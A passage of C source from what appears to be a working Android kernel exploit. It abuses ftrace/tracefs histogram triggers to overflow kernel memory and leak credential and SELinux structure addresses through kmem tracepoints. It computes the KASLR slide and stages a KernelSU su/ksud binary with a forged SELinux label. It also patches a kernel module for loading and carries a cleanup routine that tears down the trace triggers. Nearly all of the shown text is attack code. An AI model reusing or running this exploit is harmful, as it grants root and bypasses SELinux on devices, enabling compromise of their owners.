		if (read_file(TR "/events/kmem/kmem_cache_alloc/enable", eb, sizeof eb) >= 0 && atoi(eb) == 0) {
			int e = open(TR "/events/kmem/kmem_cache_alloc/enable", O_WRONLY | O_CLOEXEC);
			if (e >= 0) { write(e, "1", 1); close(e); }
		}
	}
}
static void init_trace_setup(void)
{
	if (!g_inittrace) return;
	int fd = open(TR "/kprobe_events", O_WRONLY | O_APPEND | O_CLOEXEC);
	if (fd < 0) {
		logf("inittrace: open kprobe_events fail errno=%d\n", errno);
		return;
	}
	int adds = 0;
	for (size_t i = 0; i < sizeof(g_it_probes) / sizeof(g_it_probes[0]); i++) {
		errno = 0;
		ssize_t w = write(fd, g_it_probes[i], strlen(g_it_probes[i]));
		if (w > 0) adds++;
		else logf("inittrace: add[%zu] fail w=%zd errno=%d\n", i, w, errno);
	}
	close(fd);
	char p[192], b[64];
	int okf = 0;
	for (size_t i = 0; i < sizeof(g_it_names) / sizeof(g_it_names[0]); i++) {
		snprintf(p, sizeof p, TR "/events/kprobes/%s/filter", g_it_names[i]);
		int ff = open(p, O_WRONLY | O_CLOEXEC);
		if (ff >= 0) {
			snprintf(b, sizeof b, "common_pid == %d", g_tid);
			if (write(ff, b, strlen(b)) > 0) okf++;
			close(ff);
		}
	}
	logf("inittrace: adds=%d/%zu filters=%d tid=%d\n", adds,
	     sizeof(g_it_names) / sizeof(g_it_names[0]), okf, g_tid);
	{
		char eb[16];
		if (read_file(TR "/events/kmem/kmalloc/enable", eb, sizeof eb) >= 0) g_it_km_val = atoi(eb);
		if (read_file(TR "/events/kmem/kmem_cache_alloc/enable", eb, sizeof eb) >= 0) g_it_kc_val = atoi(eb);
		int e = open(TR "/events/kmem/kmalloc/enable", O_WRONLY | O_CLOEXEC);
		if (e >= 0) { if (g_it_km_val == 1) write(e, "0", 1); close(e); }
		e = open(TR "/events/kmem/kmem_cache_alloc/enable", O_WRONLY | O_CLOEXEC);
		if (e >= 0) { if (g_it_kc_val == 1) write(e, "0", 1); close(e); }
		logf("inittrace: kmem enable saved %d/%d\n", g_it_km_val, g_it_kc_val);
	}
	{
		int t = open(TR "/trace", O_WRONLY | O_TRUNC | O_CLOEXEC);
		if (t >= 0) close(t);
	}
	{
		int e = open(TR "/events/kprobes/enable", O_WRONLY | O_CLOEXEC);
		if (e >= 0) {
			errno = 0;
			ssize_t w = write(e, "1", 1);
			logf("inittrace: kprobes enable=%zd errno=%d\n", w, errno);
			close(e);
		} else {
			logf("inittrace: enable open fail errno=%d\n", errno);
		}
	}
}
static void init_trace_dump(void)
{
	if (!g_inittrace) return;
	int fd = open(TR "/trace", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		logf("inittrace dump: open fail errno=%d\n", errno);
		return;
	}
	char buf[65536], line[1024];
	ssize_t n;
	size_t ll = 0;
	int shown = 0, matched = 0;
	while ((n = read(fd, buf, sizeof buf)) > 0) {
		for (ssize_t i = 0; i < n; i++) {
			char c = buf[i];
			if (c == '\n') {
				line[ll] = 0;
				if (strstr(line, ": it_")) {
					matched++;
					if (shown < 200) {
						logf("IT %s\n", line);
						shown++;
					}
				}
				ll = 0;
			} else if (ll + 1 < sizeof line) {
				line[ll++] = c;
			}
		}
	}
	close(fd);
	logf("inittrace dump: matched=%d shown=%d\n", matched, shown);
	{
		int e = open(TR "/events/kprobes/enable", O_WRONLY | O_CLOEXEC);
		if (e >= 0) { write(e, "0", 1); close(e); }
	}
	char p[192];
	for (size_t i = 0; i < sizeof(g_it_names) / sizeof(g_it_names[0]); i++) {
		snprintf(p, sizeof p, "-:%s\n", g_it_names[i]);
		int k = open(TR "/kprobe_events", O_WRONLY | O_APPEND | O_CLOEXEC);
		if (k >= 0) { write(k, p, strlen(p)); close(k); }
	}
	init_trace_resume_kmem();
}

/* ---- stage 0 / 1 ---- */
static int stage0(int need_xko, const char *xko_path)
{
	char path[192], b[64];
	read_file(TR "/tracing_on", b, sizeof b);
	if (b[0])
		g_tr_on_saved = atoi(b);

	snprintf(path, sizeof path, TR "/per_cpu/cpu%d/trace_pipe_raw", g_cpu);
	raw_fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
	trigger_fd = open(TR "/events/kmem/rss_stat/trigger", O_WRONLY | O_APPEND | O_CLOEXEC);
	synth_fd = open(TR "/synthetic_events", O_WRONLY | O_APPEND | O_CLOEXEC);
	tracing_fd = open(TR "/tracing_on", O_WRONLY | O_CLOEXEC);
	if (need_xko)
		xko_fd = open(xko_path, O_RDONLY | O_CLOEXEC);
	g_ev_kmalloc = (uint32_t)read_int_file(TR "/events/kmem/kmalloc/id", 270);
	g_ev_kcache = (uint32_t)read_int_file(TR "/events/kmem/kmem_cache_alloc/id", 269);

	logf("stage0: cpu=%d raw=%d trigger=%d synth=%d tracing=%d xko=%d ev=%u/%u\n",
	     g_cpu, raw_fd, trigger_fd, synth_fd, tracing_fd, xko_fd,
	     g_ev_kmalloc, g_ev_kcache);
	if (raw_fd < 0 || trigger_fd < 0 || synth_fd < 0 || tracing_fd < 0)
		return -1;
	if (need_xko && xko_fd < 0) {
		logf("  xko open failed: %s\n", strerror(errno));
		return -1;
	}
	int wr1 = (int)write(tracing_fd, "1", 1);
	int wr2 = (int)write(trigger_fd, "enable_event:kmem:kmalloc", strlen("enable_event:kmem:kmalloc"));
	int wr3 = (int)write(trigger_fd, "enable_event:kmem:kmem_cache_alloc", strlen("enable_event:kmem:kmem_cache_alloc"));
	logf("  writes: tracing_on=%d en_kmalloc=%d en_kcache=%d\n", wr1, wr2, wr3);
	/* enable_event uses soft mode: the target events stay SOFT_DISABLED until the
	 * trigger fires on a rss_stat event. Fault ~96 pages to force sync_mm_rss. */
	{
		size_t tlen = 96 * 4096UL;
		volatile char *tp = mmap(NULL, tlen, PROT_READ | PROT_WRITE,
					 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (tp != MAP_FAILED) {
			for (size_t i = 0; i < 96; i++)
				tp[i * 4096] = 1;
			munmap((void *)tp, tlen);
		}
	}
	/* clear this cpu's trace buffer */
	snprintf(path, sizeof path, TR "/per_cpu/cpu%d/trace", g_cpu);
	int tfd = open(path, O_WRONLY | O_TRUNC | O_CLOEXEC);
	if (tfd >= 0)
		close(tfd);
	else
		logf("  clear trace failed: %s\n", strerror(errno));
	drain();
	/* synth pre-write to init last_cmd with a small object */
	write(synth_fd, "x", 1);
	drain();
	/* pre-map fault pages (untouched, lazy) */
	size_t flen = (size_t)FFAULT_PAGES * 4096UL;
	g_farea = mmap(NULL, flen, PROT_READ | PROT_WRITE,
		       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (g_farea == MAP_FAILED) {
		logf("  farea mmap failed: %s\n", strerror(errno));
		return -1;
	}
	madvise(g_farea, flen, MADV_NOHUGEPAGE);
	g_fault_pages = 0;
	return 0;
}

static int stage1(uint64_t *cred_out, uint64_t *tsec_out)
{
	logf("stage1: cred/tsec leak\n");
	for (int attempt = 0; attempt < 16; attempt++) {
		errno = 0;
		int r = prctl(47, 4, 0, 0, 0);
		if (r != 0) {
			logf("  prctl ret=%d errno=%d\n", r, errno);
			return -1;
		}
		g_debug_read = (attempt == 0);
		drain();
		g_debug_read = 0;
		if (attempt == 0)
			logf("  drain: bytes=%d recs=%d ev=%d kn=%d\n", g_read_bytes, g_seen_recs, g_seen_ev, g_kn);
		int ci = -1;
		for (int i = 0; i < g_kn; i++) {
			if (g_k[i].ev == g_ev_kcache && g_k[i].req == 184 &&
			    (g_k[i].cs & 0x1FFFFFULL) == CS_CRED) {
				ci = i;
				break;
			}
		}
		if (ci < 0) {
			logf("  attempt %d: cred rec not found (kn=%d)\n", attempt, g_kn);
			continue;
		}
		uint64_t cred = g_k[ci].ptr;
		g_slide = g_k[ci].cs - PREPARE_CREDS_CS_STATIC;
		logf("  slide=%#llx (cs=%#llx align=%d)\n",
		     (unsigned long long)g_slide,
		     (unsigned long long)g_k[ci].cs,
		     (g_slide & 0x1FFFFFULL) == 0);
		uint64_t tsec = 0;
		for (int i = ci + 1; i < g_kn; i++)
			if (g_k[i].ev == g_ev_kmalloc && g_k[i].req == 24) {
				tsec = g_k[i].ptr;
				break;
			}
		logf("  attempt %d: cred=%#llx tsec=%#llx\n", attempt,
		     (unsigned long long)cred, (unsigned long long)tsec);
		if (tsec) {
			*cred_out = cred;
			*tsec_out = tsec;
			return 0;
		}
	}
	return -1;
}

/* ---- trigger writes / six step ---- */
static void make_name(uint8_t *name, uint8_t first)
{
	memset(name, 'A', 278);
	name[0] = first;
	name[253] = name[254] = name[255] = name[256] = 0x01;
	name[277] = 0x33;
}

static int do_t1(const uint8_t *name)
{
	char t1[305];
	memcpy(t1, "hist:keys=common_pid:", 21);
	memcpy(t1 + 21, name, 278);
	memcpy(t1 + 299, "=size", 5);
	t1[304] = 0;
	errno = 0;
	ssize_t w = write(trigger_fd, t1, 304);
	if (w != 304)
		logf("  T1 write=%zd errno=%d\n", w, errno);
	else
		add_clean_t1(t1);
	return (w == 304) ? 0 : -1;
}

static int build_t2(char *t2, const char *var, const uint8_t *name)
{
	int n = 0;
	memcpy(t2 + n, "hist:keys=common_pid:", 21); n += 21;
	memcpy(t2 + n, var, strlen(var)); n += (int)strlen(var);
	memcpy(t2 + n, "=3+$", 4); n += 4;
	memcpy(t2 + n, name, 278); n += 278;
	t2[n] = 0;
	return n;
}

/* returns 0 on success; on failure *perf_map_out is NULL if no overflow happened */
static int six_step(const uint8_t *name, const char *var, uint64_t v0,
		    int perf_fd, void **perf_map_out, uint64_t *slot2_out)
{
	uint8_t payload[255];
	build_payload(payload, v2_ok(v0) ? v0 : 0x4141414141414141ULL);
	*perf_map_out = NULL;

	close(g_triple_fd[2]);
	errno = 0;
	ssize_t w = write(synth_fd, payload, 255);
	int e1 = errno;
	close(g_triple_fd[1]);
	errno = 0;
	void *pm = mmap(NULL, 8192, PROT_READ, MAP_SHARED, perf_fd, 0);
	int e2 = errno;
	if (pm == MAP_FAILED) {
		logf("  six_step mmap fail errno=%d\n", e2);
		return -2;
	}
	drain();
	int ok_synth = 0, ok_map = 0, ok_map_cs = 0;
	for (int i = 0; i < g_kn; i++) {
		struct krec *r = &g_k[i];
		if (r->ev == g_ev_kmalloc && r->req == 256 &&
		    r->ptr == g_triple_addr[2])
			ok_synth = 1;
		if (r->req == 248 && r->alloc == 256 && r->ptr == g_triple_addr[1]) {
			ok_map = 1;
			if ((r->cs & 0x1FFFFFULL) == CS_RBALLOC)
				ok_map_cs = 1;
		}
	}
	if (!ok_synth || !ok_map) {
		logf("  six_step precheck FAIL synth=%d map=%d (w=%zd/%d) slot2=%#llx slot1=%#llx\n",
		     ok_synth, ok_map, w, e1,
		     (unsigned long long)g_triple_addr[2],
		     (unsigned long long)g_triple_addr[1]);
		int shown = 0;
		for (int i = 0; i < g_kn && shown < 8; i++) {
			struct krec *r = &g_k[i];
			if ((r->ev == g_ev_kmalloc || r->ev == g_ev_kcache) &&
			    r->alloc == 256) {
				logf("    k256: req=%llu ptr=%#llx cs=%#llx\n",
				     (unsigned long long)r->req,
				     (unsigned long long)r->ptr,
				     (unsigned long long)r->cs);
				shown++;
			}
		}
		munmap(pm, 8192);
		return -3;
	}
	close(g_triple_fd[0]);
	char t2[320];
	int n = build_t2(t2, var, name);
	errno = 0;
	ssize_t w2 = write(trigger_fd, t2, (size_t)n);
	int e3 = errno;
	drain();
	int ok_expr = 0;
	for (int i = 0; i < g_kn; i++) {
		struct krec *r = &g_k[i];
		if (r->ev == g_ev_kmalloc && r->req == 256 &&
		    r->ptr == g_triple_addr[0])
			ok_expr = 1;
	}
	*perf_map_out = pm;
	*slot2_out = g_triple_addr[2];
	logf("  six_step: synth=%zd/%d mmap=%d T2=%zd/%d pre(synth=%d map=%d/%d) expr=%d\n",
	     w, e1, e2, w2, e3, ok_synth, ok_map, ok_map_cs, ok_expr);
	if (w2 == n)
		add_clean_t2(var);
	if (w2 != n || !ok_expr)
		return -4;
	return 0;
}


static ssize_t enforce_write_leak(int fd, const char *val, uint64_t *nodes,
				  int maxnodes, int *nnew, int *nrep, int *out_err)
{
	drain();
	errno = 0;
	ssize_t w = write(fd, val, 1);
	int e = errno;
	drain();
	int c = 0, u = 0;
	for (int i = 0; i < g_kn; i++) {
		struct krec *k = &g_k[i];
		if (k->ev != g_ev_kcache || k->req != 72)
			continue;
		uint64_t low = k->cs & 0x1FFFFFULL;
		logf("    avc72: ptr=%#llx low21=%#llx\n",
		     (unsigned long long)k->ptr, (unsigned long long)low);
		if (low == CS_AVC_NEW) {
			if (c < maxnodes)
				nodes[c++] = k->ptr;
		} else if (low == CS_AVC_UPD) {
			u++;
		}
	}
	*nnew = c;
	*nrep = u;
	*out_err = e;
	return w;
}

static void write_enable_zero(const char *path)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC);
	if (fd >= 0) {
		write(fd, "0", 1);
		close(fd);
	}
}

/* ---- pause tracepoints before init_module -------------------------------
 * The kmalloc/kmem_cache_alloc tracepoints stay enabled after the heap
 * grooming rounds.  KSU's apply_kernelsu_rules() duplicates and parses the
 * ~3 MB SELinux policy (tens of thousands of allocations), and every one
 * of them was being formatted into the 1410 KB trace ring: measured +60 ms
 * on the same operation with tracing on.  Nothing after the AVC flips
 * needs those events unless init_module has to be retried (EPERM/EACCES),
 * in which case trace_reenable() restores them via the same rss_stat
 * trigger trick used at stage0. */
static int g_quiesced;
static double now_ms(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return ts.tv_sec * 1000.0 + ts.tv_nsec / 1e6;
}
/* The main engine is pinned to g_cpu for per-CPU trace reads.  Children
 * (launcher, ksud stager, cleaner) inherit that mask; widen them back to
 * all online CPUs so they do not serialize with the engine / each other. */
static void widen_affinity(void)
{
	cpu_set_t set;
	CPU_ZERO(&set);
	long nc = sysconf(_SC_NPROCESSORS_ONLN);
	if (nc < 1)
		nc = 1;
	if (nc > CPU_SETSIZE)
		nc = CPU_SETSIZE;
	for (long i = 0; i < nc; i++)
		CPU_SET((int)i, &set);
	(void)sched_setaffinity(0, sizeof set, &set);
}
static void trigger_fault_pages(void)
{
	size_t flen = 96 * 4096UL;
	volatile char *p = mmap(NULL, flen, PROT_READ | PROT_WRITE,
				MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (p != MAP_FAILED) {
		for (size_t i = 0; i < 96; i++)
			p[i * 4096] = 1;
		munmap((void *)p, flen);
	}
}
static void trace_quiesce(void)
{
	if (g_quiesced || trigger_fd < 0)
		return;
	double t0 = now_ms(), t;
	const char *s1 = "!enable_event:kmem:kmalloc";
	const char *s2 = "!enable_event:kmem:kmem_cache_alloc";
	write(trigger_fd, s1, strlen(s1));
	write(trigger_fd, s2, strlen(s2));
	t = now_ms();
	logf("  quiesce: rm_enable %.2f ms\n", t - t0);
	t0 = t;
	/* T1/T2 hist triggers stay registered until the end-of-run cleaner
	 * removes them; they do not interfere with disable_event and are not
	 * needed for the disable path.  Keeping them here saves ~16 ms. */
	const char *de1 = "disable_event:kmem:kmalloc";
	const char *de2 = "disable_event:kmem:kmem_cache_alloc";
	write(trigger_fd, de1, strlen(de1));
	write(trigger_fd, de2, strlen(de2));
	t = now_ms();
	logf("  quiesce: reg_disable %.2f ms\n", t - t0);
	t0 = t;
	trigger_fault_pages();
	t = now_ms();
	logf("  quiesce: fault %.2f ms\n", t - t0);
	const char *d1 = "!disable_event:kmem:kmalloc";
	const char *d2 = "!disable_event:kmem:kmem_cache_alloc";
	write(trigger_fd, d1, strlen(d1));
	t = now_ms(); double tq1 = t - t0; t0 = t;
	write(trigger_fd, d2, strlen(d2));
	t = now_ms(); double tq2 = t - t0; t0 = t;
	write_enable_zero(TR "/events/kmem/kmalloc/enable");
	t = now_ms(); double tq3 = t - t0; t0 = t;
	write_enable_zero(TR "/events/kmem/kmem_cache_alloc/enable");
	t = now_ms(); double tq4 = t - t0; t0 = t;
	if (tracing_fd >= 0)
		write(tracing_fd, "0", 1);
	t = now_ms(); double tq5 = t - t0;
	g_quiesced = 1;
	logf("  quiesce: finish %.2f ms (rmd=%.2f/%.2f en0=%.2f/%.2f ton=%.2f)\n",
	     (tq1 + tq2 + tq3 + tq4 + tq5) + 0.0, tq1, tq2, tq3, tq4, tq5);
}
static void trace_reenable(void)
{
	if (!g_quiesced || trigger_fd < 0)
		return;
	const char *e1 = "enable_event:kmem:kmalloc";
	const char *e2 = "enable_event:kmem:kmem_cache_alloc";
	write(trigger_fd, e1, strlen(e1));
	write(trigger_fd, e2, strlen(e2));
	trigger_fault_pages();
	if (tracing_fd >= 0)
		write(tracing_fd, "1", 1);
	g_quiesced = 0;
	logf("  reenable: kmem events + tracing_on on\n");
}

static void cleanup(void)
{
	/* Stop any perf event that may still be enabled (e.g. its DISABLE
	 * ioctl was denied after a fake-SID cred write): close() has no
	 * file_permission hook and tears the event down.  Must run before
	 * the 96-page touch below, which would otherwise generate fault
	 * samples into whatever the overflowed ring buffer points at. */
	if (g_perf0 >= 0) { close(g_perf0); g_perf0 = -1; }
	if (g_perf1 >= 0) { close(g_perf1); g_perf1 = -1; }
	double c0 = now_ms(), ct;
	if (trigger_fd >= 0) {
		/*
		 * 1) Remove the enable_event triggers first.  Trigger list
		 * iteration runs newest-first on a single rss_stat event, so
		 * if enable_event stayed registered it would clear the
		 * SOFT_DISABLED bit that disable_event sets, leaving the kmem
		 * events enabled forever (we cannot write their enable files
		 * directly from the shell domain).
		 */
		if (!g_quiesced) {
			const char *s1 = "!enable_event:kmem:kmalloc";
			const char *s2 = "!enable_event:kmem:kmem_cache_alloc";
			write(trigger_fd, s1, strlen(s1));
			write(trigger_fd, s2, strlen(s2));
		}
		ct = now_ms();
		logf("  cleanup: rm_enable %.2f ms\n", ct - c0);
		c0 = ct;
		/*
		 * 2) Remove T2 (expression) triggers using a short twin
		 * expression with the same field shape.  Re-writing the real
		 * T2 string would re-parse `3+$<278-byte NAME>` and hit the
		 * expr_str() overflow a second time, this time into an
		 * uncontrolled kmalloc-256 neighbour (delayed panic).
		 */
		for (int i = g_nt2 - 1; i >= 0; i--) {
			char b[128];
			int l = snprintf(b, sizeof b,
					 "!hist:keys=common_pid:%s=1+size",
					 g_clean_t2var[i]);
			if (l <= 0 || l >= (int)sizeof b)
				continue;
			errno = 0;
			ssize_t w = write(trigger_fd, b, (size_t)l);
			logf("  cleanup: rm T2 '%s' -> %zd errno=%d\n",
			     g_clean_t2var[i], w, errno);
		}
		g_nt2 = 0;
		ct = now_ms();
		logf("  cleanup: rm_T2 %.2f ms\n", ct - c0);
		c0 = ct;
		/* T1 has a long var name but no expression: no expr_str overflow */
		for (int i = g_nt1 - 1; i >= 0; i--) {
			char b[322];
			size_t l = strlen(g_clean_t1[i]);
			b[0] = '!';
			memcpy(b + 1, g_clean_t1[i], l);
			errno = 0;
			ssize_t w = write(trigger_fd, b, l + 1);
			logf("  cleanup: rm T1 -> %zd errno=%d\n", w, errno);
		}
		g_nt1 = 0;
		ct = now_ms();
		logf("  cleanup: rm_T1 %.2f ms\n", ct - c0);
		c0 = ct;
		/*
		 * 3) Register disable_event triggers and force rss_stat events
		 * so the trigger marks the kmem events SOFT_DISABLED.  When
		 * trace_quiesce() already did this before init_module the kmem
		 * events are off and only the hist trigger cleanup above is
		 * needed here.
		 */
		if (!g_quiesced) {
			const char *de1 = "disable_event:kmem:kmalloc";
			const char *de2 = "disable_event:kmem:kmem_cache_alloc";
			write(trigger_fd, de1, strlen(de1));
			write(trigger_fd, de2, strlen(de2));
			size_t flen = 96 * 4096UL;
			volatile char *p = mmap(NULL, flen, PROT_READ | PROT_WRITE,
						MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
			if (p != MAP_FAILED) {
				for (size_t i = 0; i < 96; i++)
					p[i * 4096] = 1;
				munmap((void *)p, flen);
			}
			/*
			 * 4) Removing the disable_event trigger now drops sm_ref
			 * to 0 while SOFT_DISABLED is set, so the kernel clears
			 * ENABLED and unregisters the tracepoint (enable file
			 * reads 0).
			 */
			const char *d1 = "!disable_event:kmem:kmalloc";
			const char *d2 = "!disable_event:kmem:kmem_cache_alloc";
			write(trigger_fd, d1, strlen(d1));
			write(trigger_fd, d2, strlen(d2));
			/* also works when running as root; harmless EACCES in shell domain */
			write_enable_zero(TR "/events/kmem/kmalloc/enable");
			write_enable_zero(TR "/events/kmem/kmem_cache_alloc/enable");
		}
		ct = now_ms();
		logf("  cleanup: disable_seq %.2f ms\n", ct - c0);
		c0 = ct;
	}
	if (tracing_fd >= 0 && g_tr_on_saved >= 0)
		write(tracing_fd, g_tr_on_saved ? "1" : "0", 1);
	{
		char tb[1024], eb[32];
		int n = read_file(TR "/events/kmem/rss_stat/trigger", tb, sizeof tb - 1);
		if (n >= 0) {
			int hist = 0;
			for (const char *q = tb; (q = strstr(q, "hist:keys=")); q++)
				hist++;
			logf("  cleanup: trigger file len=%d hist_left=%d\n", n, hist);
		} else {
			logf("  cleanup: trigger read failed errno=%d\n", errno);
		}
		int e1 = -9, e2 = -9, e3 = -9;
		if (read_file(TR "/events/kmem/kmalloc/enable", eb, sizeof eb) >= 0)
			e1 = atoi(eb);
		if (read_file(TR "/events/kmem/kmem_cache_alloc/enable", eb, sizeof eb) >= 0)
			e2 = atoi(eb);
		if (read_file(TR "/events/kmem/rss_stat/enable", eb, sizeof eb) >= 0)
			e3 = atoi(eb);
		logf("  cleanup: enable kmalloc=%d kcache=%d rss=%d\n", e1, e2, e3);
	}
	logf("  cleanup: tail %.2f ms\n", now_ms() - c0);
}

/* ---- cleaner child -------------------------------------------------------
 * Forked BEFORE the perf events are opened, so it holds no reference to the
 * perf file: the parent's close() after a denied DISABLE ioctl really tears
 * the event down.  It keeps the real shell cred and runs cleanup() when the
 * parent closes the pipe (or dies), because after a fake-SID cred write the
 * parent itself can no longer write tracefs. */
static void start_cleaner(void)
{
	if (g_cleaner_pid > 0)
		return;
	int pfd[2];
	if (pipe2(pfd, O_CLOEXEC) != 0)
		return;
	struct cleaner_shared *cs = mmap(NULL, sizeof *cs, PROT_READ | PROT_WRITE,
					 MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (cs == MAP_FAILED)
		cs = NULL;
	pid_t p = fork();
	if (p < 0) {
		close(pfd[0]);
		close(pfd[1]);
		return;
	}
	if (p == 0) {
		close(pfd[1]);
		char c;
		ssize_t rr = read(pfd[0], &c, 1); /* EOF when parent closes/dies */
		(void)rr;
		close(pfd[0]);
		widen_affinity();
		size_t base = g_loglen;
		if (cs) {
			g_nt1 = cs->nt1;
			for (int i = 0; i < g_nt1 && i < 8; i++) {
				memcpy(g_clean_t1[i], cs->t1[i], 320);
				g_clean_t1[i][319] = 0;
			}
			g_nt2 = cs->nt2;
			for (int i = 0; i < g_nt2 && i < 8; i++) {
				memcpy(g_clean_t2var[i], cs->t2var[i], 16);
				g_clean_t2var[i][15] = 0;
			}
			if (cs->tr_on_saved >= 0)
				g_tr_on_saved = cs->tr_on_saved;
			g_quiesced = cs->quiesced;
		}
		cleanup();
		if (cs && cs->loglen > 0) {
			size_t n = cs->loglen;
			if (n > sizeof(cs->log))
				n = sizeof(cs->log);
			size_t off = 0;
			while (off < n) {
				ssize_t w = write(1, cs->log + off, n - off);
				if (w <= 0)
					break;
				off += (size_t)w;
			}
		}
		if (g_loglen > base) {
			size_t off = base;
			while (off < g_loglen) {
				ssize_t w = write(1, g_log + off, g_loglen - off);
				if (w <= 0)
					break;
				off += (size_t)w;
			}
		}
		_exit(0);
	}
	close(pfd[0]);
	g_cleaner_wfd = pfd[1];
	g_cleaner_pid = p;
	g_cs = cs;
}

/* hand the parent's log + trigger names to the cleaner child and wait for it */
static void finish_cleaner(void)
{
	if (g_cleaner_pid <= 0)
		return;
	dump_marks();
	if (g_cs) {
		size_t n = g_loglen < sizeof(g_cs->log) ? g_loglen : sizeof(g_cs->log);
		memcpy(g_cs->log, g_log, n);
		g_cs->loglen = n;
		g_cs->nt1 = g_nt1;
		for (int i = 0; i < g_nt1 && i < 8; i++)
			memcpy(g_cs->t1[i], g_clean_t1[i], 320);
		g_cs->nt2 = g_nt2;
		for (int i = 0; i < g_nt2 && i < 8; i++)
			memcpy(g_cs->t2var[i], g_clean_t2var[i], 16);
		g_cs->tr_on_saved = g_tr_on_saved;
		g_cs->quiesced = g_quiesced;
	}
	if (g_cleaner_wfd >= 0) {
		close(g_cleaner_wfd);
		g_cleaner_wfd = -1;
	}
	int st = 0;
	(void)waitpid(g_cleaner_pid, &st, 0);
	g_cleaner_pid = -1;
}

/* Read a ko image into memory while the real SID can still open files. */
static int preload_ko(const char *path, uint8_t **out, size_t *out_len)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		logf("  preload open %s failed errno=%d\n", path, errno);
		return -1;
	}
	struct stat st;
	if (fstat(fd, &st) != 0 || st.st_size <= 0) {
		logf("  preload stat %s failed errno=%d\n", path, errno);
		close(fd);
		return -1;
	}
	size_t len = (size_t)st.st_size;
	uint8_t *img = malloc(len);
	if (!img) {
		close(fd);
		return -1;
	}
	size_t got = 0;
	while (got < len) {
		ssize_t r = read(fd, img + got, len - got);
		if (r <= 0)
			break;
		got += (size_t)r;
	}
	close(fd);
	if (got != len) {
		logf("  preload short %zu/%zu\n", got, len);
		free(img);
		return -1;
	}
	logf("  preloaded %s (%zu bytes)\n", path, len);
	*out = img;
	*out_len = len;
	return 0;
}

static int copy_file_mode(const char *src, const char *dst, mode_t mode)
{
	char buf[65536];
	int in = open(src, O_RDONLY | O_CLOEXEC);
	if (in < 0) {
		logf("  copy open %s failed errno=%d\n", src, errno);
		return -1;
	}
	(void)unlink(dst);
	int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
	if (out < 0) {
		logf("  copy create %s failed errno=%d\n", dst, errno);
		close(in);
		return -1;
	}
	ssize_t n;
	while ((n = read(in, buf, sizeof buf)) > 0) {
		char *p = buf;
		while (n > 0) {
			ssize_t w = write(out, p, (size_t)n);
			if (w <= 0) {
				logf("  copy write %s failed errno=%d\n", dst, errno);
				close(in);
				close(out);
				return -1;
			}
			p += w;
			n -= w;
		}
	}
	close(in);
	close(out);
	(void)chmod(dst, mode);
	return n < 0 ? -1 : 0;
}

static int stage_ksud(const char *src)
{
	(void)mkdir("/data/adb", 0700);
	(void)mkdir("/data/adb/ksu", 0700);
	(void)mkdir("/data/adb/ksu/bin", 0700);
	(void)mkdir("/data/adb/modules", 0700);
	int rc = copy_file_mode(src, "/data/adb/ksud", 0755);
	if (rc != 0) {
		logf("  stage ksud FAIL rc=%d errno=%d\n", rc, errno);
		return rc;
	}
	(void)unlink("/data/adb/ksu/bin/ksud");
	(void)unlink("/data/adb/ksu/bin/su");
	(void)symlink("/data/adb/ksud", "/data/adb/ksu/bin/ksud");
	(void)symlink("/data/adb/ksud", "/data/adb/ksu/bin/su");
	logf("  stage ksud ok (0755, symlinks)\n");
	return 0;
}

static int label_ksud(const char *path)
{
	static const char label[] = "u:object_r:ksu_file:s0";
	errno = 0;
	int r = lsetxattr(path, "security.selinux", label, sizeof label, 0);
	int e = errno;
	logf("  label ksud rc=%d errno=%d\n", r, e);
	return r;
}

static int meta_value(const char *bundle, const char *key, char *out, size_t n)
{
	char path[512], line[512];
	size_t kl = strlen(key);
	snprintf(path, sizeof path, "%s/meta", bundle);
	FILE *f = fopen(path, "r");
	if (!f)
		return -1;
	out[0] = 0;
	while (fgets(line, sizeof line, f)) {
		if (!strncmp(line, key, kl) && line[kl] == '=') {
			snprintf(out, n, "%s", line + kl + 1);
			char *nl = strchr(out, '\n');
			if (nl) *nl = 0;
			nl = strchr(out, '\r');
			if (nl) *nl = 0;
			fclose(f);
			return 0;
		}
	}
	fclose(f);
	return -1;
}

static uint32_t get_le32(const uint8_t *p)
{
	return (uint32_t)p[0] | ((uint32_t)p[1] << 8) |
	       ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static void put_le32(uint8_t *p, uint32_t v)
{
	p[0] = (uint8_t)v;
	p[1] = (uint8_t)(v >> 8);
	p[2] = (uint8_t)(v >> 16);
	p[3] = (uint8_t)(v >> 24);
}

/* Fast patch for the Nova 35207 manager.ko (587968 B) late-load path:
 *  - .text+0x10b4c: mov x0,x22 -> b 0x10bfc (skip backup_sepolicy dup)
 *  - .init.text+0x19c: bl track_throne -> nop, and disable its CALL26 reloc
 *  - .data+0xe0: ksu_manager_appid -1 -> manager uid
 * Returns 1 when a patched copy was written to out_dir/manager.fast.ko. */
static int fastpatch_ko(const char *bundle, const char *out_dir,
			char *outp, size_t on)
{
	if (g_mgr_uid <= 0 || strcmp(g_mgr_pkg, "com.sukisu.nova") != 0)
		return 0;
	char path[512];
	snprintf(path, sizeof path, "%s/manager.ko", bundle);
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 0;
	struct stat st;
	if (fstat(fd, &st) != 0 || st.st_size != 587968) {
		close(fd);
		return 0;
	}
	size_t len = 587968;
	uint8_t *d = malloc(len);
	if (!d) {
		close(fd);
		return 0;
	}
	size_t off = 0;
	while (off < len) {
		ssize_t n = read(fd, d + off, len - off);
		if (n <= 0)
			break;
		off += (size_t)n;
	}
	close(fd);
	if (off != len)
		goto no;
	const size_t o1 = 0x7000 + 0x10b4c;
	const size_t o2 = 0x22368 + 0x19c;
	const size_t rbase = 0x44d68, rsize = 0x2eb0;
	const size_t o3 = 0x400b0 + 0xe0;
	if (get_le32(d + o1) != 0xaa1603e0)
		goto no;
	if (get_le32(d + o2) != 0x94000000)
		goto no;
	if (get_le32(d + o3) != 0xffffffff)
		goto no;
	int found = 0;
	size_t rent = 0;
	for (size_t i = 0; i < rsize; i += 24) {
		uint64_t ro = 0, ri = 0;
